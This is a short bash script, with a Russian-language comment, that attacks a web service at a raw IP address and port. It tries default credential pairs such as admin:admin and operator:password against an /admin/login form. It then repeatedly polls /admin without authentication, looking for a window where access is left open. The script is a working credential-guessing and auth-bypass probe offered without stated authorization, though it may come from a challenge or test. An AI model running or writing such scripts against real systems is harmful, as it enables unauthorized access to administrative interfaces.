#!/bin/bash
B=http://89.108.127.99:15248
for C in 'operator:operator' 'admin:admin' 'operator:password' 'asterion:asterion'; do
  U=${C%%:*}; P=${C##*:}
  sleep 0.3
  printf 'login %s -> %s | %s\n' "$U" "$(curl -s -m 10 -o /tmp/ast/l -w '%{http_code} redirect=%{redirect_url}' -X POST "$B/admin/login" --data-urlencode "username=$U" --data-urlencode "password=$P" --data-urlencode 'next=/admin')" "$(head -c 80 /tmp/ast/l)"
done
echo '== поллинг /admin без auth (окно отдыха?) =='
for i in $(seq 1 12); do
  sleep 10
  printf 't=%ss GET /admin -> %s\n' "$((i * 10))" "$(curl -s -m 8 -o /tmp/ast/a -w '%{http_code} redirect=%{redirect_url}' "$B/admin")"
done
echo DONE
